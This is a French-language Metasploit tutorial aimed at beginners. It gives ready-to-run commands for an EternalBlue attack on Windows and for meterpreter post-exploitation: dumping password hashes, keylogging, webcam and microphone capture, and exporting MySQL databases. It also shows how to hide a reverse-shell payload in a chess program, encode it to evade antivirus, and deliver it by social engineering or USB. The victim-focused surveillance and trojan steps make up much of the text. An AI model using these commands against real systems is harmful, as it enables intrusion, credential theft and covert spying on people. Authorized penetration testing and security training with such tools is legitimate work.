# Ref: Metasploit Basics for hacker

## Introduction

### C'est quoi Metasploit ?

**Metasploit** est un **framework open-source** dédié au **test d'intrusion** (pentesting) et au **développement d'exploits**. C'est le framework d'exploitation le plus largement utilisé. Metasploit est un outil puissant qui prend en charge toutes les phases d'un test d'intrusion (pentest), depuis la collecte d'informations jusqu'à la post-exploitation. 

Avant la création de Metasploit en 2003 par HD Moore, les pentesters et chercheurs en sécurité devaient développer manuellement leurs exploits, souvent à partir de zéro, en assemblant des preuves de concept (PoC) fragmentaires ou en écrivant du code personnalisé pour chaque vulnérabilité. Cette approche était laborieuse, peu standardisée et réservée aux experts capables de maîtriser l’assembly, le débogage et les subtilités des protocoles réseau. Les outils comme **Nmap** ou **Nessus** aidaient à identifier les vulnérabilités, mais l’exploitation restait artisanale. Metasploit a révolutionné ce paysage en centralisant les exploits dans une bibliothèque modulaire, automatisant les étapes clés et rendant le pentesting accessible même aux débutants. Son arrivée a marqué le passage d’un hacking "artisanal" à une discipline structurée, tout en posant des questions éthiques sur la démocratisation des outils d’attaque.

Metasploit permet aux professionnels de la cybersécurité (hackers éthiques, pentesters, experts en sécurité) de : 

1. **Détecter des vulnérabilités** dans des systèmes.
2. **Développer et exécuter des exploits** pour exploiter ces failles.
3. **Effectuer des tests de sécurité** de manière structurée.
4. **Simuler des attaques** pour évaluer les défenses d'un réseau ou d'un système.

### Principaux Composants de metasploit
Les principaux composants de Metasploit peuvent être résumés comme suit :

1. msfconsole : L'interface principale en ligne de commande.
2. Modules : Composants fonctionnels comme les exploits, scanners, payloads, etc.
3. Outils : Programmes autonomes utiles pour la recherche de vulnérabilités, l'évaluation des failles ou les tests d'intrusion.

### Les modules

| **Type**          | **Rôle**                                                                 | **Exemple**                                  |
|-------------------|-------------------------------------------------------------------------|--------------------------------------------|
| **Exploits**      | Exploitent des vulnérabilités spécifiques (CVE, bugs logiciels).          | `exploit/windows/smb/ms17_010_eternalblue` |
| **Payloads**      | Code exécuté après une exploitation réussie (shells, backdoors).         | `windows/meterpreter/reverse_tcp`          |
| **Auxiliary**     | Outils de scan, brute-force, fuzzing, ou collecte d’infos.               | `auxiliary/scanner/ssh/ssh_login`         |
| **Post**          | Post-exploitation : extraction de données, pivotement, persistance.      | `post/windows/gather/hashdump`            |
| **Encoders**      | Obfusquent les payloads pour contourner les antivirus.                   | `x86/shikata_ga_nai`                      |
| **NOPs**          | Stabilisent les exploits (instructions "No Operation").                  | `nop/x86/single_byte`                     |

## Premiers pas sur Metasploit

### Démarrage de Metasploit
Sur kali linux, vous pouvez démarrer Metasploit de deux façons, avec l'interface graphique, soit directement dans le terminal avec la commande suivante: 

```
msfconsole
```
Une fois Metasploit démarré, on a le prompt suivant

```
msfX >
```
Ici, X indique la version de Metasploit utilisé. Sur la version 6, j'ai le prompt suivant 

```
msf6 >
```
A partir de ce prompt, vous pouvez accéder à la majorité des fonctionnallités de Metasploit en connaissant juste quelques commandes comme :
1. search
2. use
3. show
4. set
5. info
6. exploit
7. options
8. exit
9. sessions

### La Commande search

Assumons que nous voulons exploiter une vulnérabilité de Windows 7 liée à l'exploit EternalBlue.

Note :
> EternalBlue est un exploit développé par la NSA (National Security Agency) et divulgué par le groupe Shadow Brokers en 2017, ciblant une vulnérabilité critique (*CVE-2017-0144*) dans le protocole SMBv1 de Windows. Il permet une exécution de code à distance (RCE) avec les privilèges SYSTEM, exploitant une faille de corruption mémoire pour prendre le contrôle d'une machine non patchée (comme Windows 7 ou Server 2008). Popularisé par des malwares comme WannaCry et NotPetya, EternalBlue reste emblématique des risques liés aux vulnérabilités zero-day et à l'importance des mises à jour de sécurité. Son utilisation dans Metasploit simplifie les tests d'intrusion légitimes, mais son usage malveillant a causé des ravages mondiaux, soulignant la nécessité de désactiver SMBv1 et d'appliquer le patch MS17-010.

Pour trouver tous les modules avec le mot clé "eternalblue", on peut simplement entrer la commande: 

```
search eternalblue
```

On peut être encore plus précis en précisant qu'on cherche des exploits qui fonctionnent sur Windows avec la commande suivante:

```
search platform:windows type:exploit eternalblue
```

Vous pouvez apprendre un peu plus de la commande search en entrant la commande :

```
help search
```
Il faut noter, qu'on peut aussi faire une recherche par
- auteur
- cve
- date
- etc.

Exemple:

```
search cve:cve-2019-0708
```

### La commande use
Une fois on a localisé le module qu'on veut utiliser, la commande use permet de charger le module. Le format de la commande est le suivant: 

```
use <nom_module>
```

Exemple:

```
use exploit/windows/smb/ms17_010_eternalblue
```

### La commande info

La commande info affiche toutes les informations clées concernant le module:

1. Les métadonnées comme le nom, le rank, etc.
2. les targets (cibles)
3. les options ayant besoin d'être configurer
4. le payload
5. la description du module
6. etc.

### La commande show

Cette commande peut être utilisé dans plusieurs contextes. D'habitude, cette commande est utilisée pour afficher les informations comme le payload, les options, les targets, ou les modules. 

Si vous voulez par exemple afficher tous les payloads qui peuvent être utilisé avec cet exploit, vous entrerez la commande:

```
show payloads
```

### La commande set

Pour selectionner le payload à utiliser, on utilisera la commande set.

```
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```
Ici, on peut utiliser la commande `show options` pour afficher les options obligatoires et optionnelles.

Par exemple, l'option RHOSTS (Remote Hosts) est obligatoire pour ce payload et représente l'adresse ip cible (adresse de votre victime). 

Pour configurer l'adresse IP (RHOSTS) on va utiliser la commande set comme suit:

```
set RHOSTS <ip_adresse>
```
Exemple
```
set RHOSTS 192.168.1.101
```
### La commande exploit

La commande exploit permet de lancer l'attaque après avoir fait toutes les configurations requises.

```
exploit
```
Certains modules utilise plutôt la commande `run` à la place de `exploit`.

### Exemple complet avec EternalBlue

```
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
show payloads
set PAYLOAD payload/windows/x64/meterpreter/reverse_tcp
show options
set rhost 10.1.1.105
set lhost 10.1.1.101
exploit
```

## Post Exploitation avec Metasploit

Il est vrai qu'on ne cherche pas à compromettre un système juste pour se contenter de voir le prompt mais pour un objectif. Cet objectif est souvent rattaché à la phase de Post Exploitation de le monde du Hacking/Pentesting. 

En dehors du cadre éthique, on passe à **la phase de récupération des trésors** : mots de passe, fichiers sensibles...

L'exploit nous permet d'entrer dans le système et c'est le payload qui nous permet de nous y connecter et y rester. Mais dès lors qu'on est dans le système, on a besoid de décider ce que nous voulons faire dédans. Est-ce que nous voulons :
1. Récupérer les mots de passe ?
2. Écouter les conversations ?
3. Placer un keylogger sur le système pour enregistrer toutes les frappes du clavier ?
4. Allumer la caméra, prendre des captures d'écran, ou bien suivre le flux vidéo ?
5. Scanner le réseau pour trouver un système particulier, comme un serveur de base de données ?
6. Ou utiliser ce système pour attaquer et prendre le contrôle du réseau entier ?

Le type de module qui nous permet de faire ce genre des choses est le type post.

On peut utiliser la même commande `search` utilisé précédemment comme suit:

```
search type:post
```
ou spécifiquement pour Windows avec:

```
search type:post platform:windows
```

En plus des modules post-exploitation, meterpreter a aussi un nombre des commandes intéressant. Pour en avoir une idée, il suffit de taper la commande `help`. Ces commandes ne sont pas universelles et dépendent de la version du meterpreter utilisé. 

Ici nous avons le prompt suivant 

```
meterpreter >
```

La commande `idletime` affiche le temps d'inactivité de l'utilisateur. Avec un petit intervalle d'inactivité, ça nous previent que l'utilisateur est soit devant son ordi ou dans le parage.

Si on a accéder au système sans le droit d'administrateur, la commande `hashdump` nous permet d'afficher tous les hashes de tous les mots de passe des utilisateurs.

```
hashdump
```
Pour pouvoir récupérer ces hashes, il est préférable de les enregistrer dans un fichier (en utilisant une redirection de la sortie). Voici la commande:

```
hashdump > filename
```

Exemple 

```
hashdump > hashes
```

Ensuite on passe au téléchargement de ce fichier avec la commande suivante:

```
download hashes
```

⚠️ Dans certains cas, la commande `hushdump` ne fonctionne pas. Dans ce cas, on fait recours à un autre outil Mimikatz

[Lire les détails ici](https://hackers-arise.com/metasploit-basics-part-21-capturing-credentials-with-mimikatz/)


On peut vérifier si l'ordinateur de la victime a une webcam avec la commande suivante:

```
webcam_list
```
Faire une capture (prendre une photo) :

```
webcam_snap
```
Avec cette commande, meterpreter prend la photo et l'affiche sur notre bureau.

Pour démarrer le flux vidéo en streaming, la commande suivante est utilisée :

```
webcam_stream
```
Cette commande affiche le flux vidéo dans le navigateur par défaut sur notre Ordi.

**Ecouter les frappes du clavier**

Comme l'écoute des frappes du clavier ne peut être attaché qu'à un seul processus, on a besoin de voir d'abord les processus en cours d'exécution sur l'ordinateur de la victime. Ça peut être Ms Word, Notepad, Chrome, etc.

Pour afficher les processus on doit entrer la commande 

```
ps
```

Pour attacher notre keylogger à un processus, on a besoin de migrer à ce process en utilisant son PID (Process ID)

exemple comande:

```
migrate 2396
```
Ensuite on a besoin de taper la commande: 

```
keyscan_start
```

Pour récupérer le resultat de cette écoute du clavier on va taper la commande

```
keyscan_dump
```

De manière similaire la commande `record_mic` permet d'enregistrer avec le microphone de la victime.

**Post Exploitation de MySQL**

À partir de la commande hashdump ou mimkatz, on peut recupérer les passwords à partir des hashes. La liste des hashes récupérée inclu la liste des mots de passes des services en cours d'exécution comme les bases de données. Et dès lors qu'on a les mots de passe... Que faire ^_^  ? 

**Connexion à la base de donnée**

Premièrement, on a besoin de passer au shell Windows à partir de meterpreter avec juste la commande 

```
shell
```
Et puis se connecter à MySQL

```
mysql -u root -p
```

Une fois on a parcouru la liste des bases de données, on peut voir ce qui nous intéresse et l'exporter avec la commande:

```
mysqldump -u root -p -h ip_address database_name > backup.sql
```

## Creation d'un payload à insérer dans un .exe

Pour ce faire, on utilise msfvenom. 

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<your_local_ip> LPORT=<choose_a_port> -k -x /usr/share/chess.exe -e x86/shikata_ga_nai -a x64 -i 200 -f exe > bestdigitalchess.exe
```

Sur notre Kali Linux, on a besoin d'ouvrir le multi-handler dans metasploit pour recevoir la connexion.

```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
```

Pour la méthode précédente on a besoin de faire exécuter le logiciel à notre victime en se servant des techniques d'ingénierie sociale.
Mais si on a l'acces physique à un ordi, on peut plutôt procéder comme suit:

```
msvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.103 LPORT=4444 -f exe > malware
```
copier le ficher malware sur un flash disk

Démarrer le handler sur Kali avant d'exécuter le malware sur l'ordinateur de la victime

```
msfconsole
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.1.103
set LPORT 4444
exploit
```

Après, copier le malware sur l'ordi de la victime, puis l'exécuter en tant qu'admin pour avoir l'accès avec les privilèges d'administrateur.

## Conclusion

On se rend compte que les possibilités de Metasploit sont illimités. Et avec cette dernière partie, nous insistons sur l'importance de la sécurité physique des équipements informatiques. Avec certaines techniques, il suffit seulement d'un accès physique d'une minute pour prendre le contrôle d'un système.

Nous espérons que cette expérience nous est beaucoup plus bénéfique comme responsable de la sécurité informatique des systèmes d'information des entreprises.

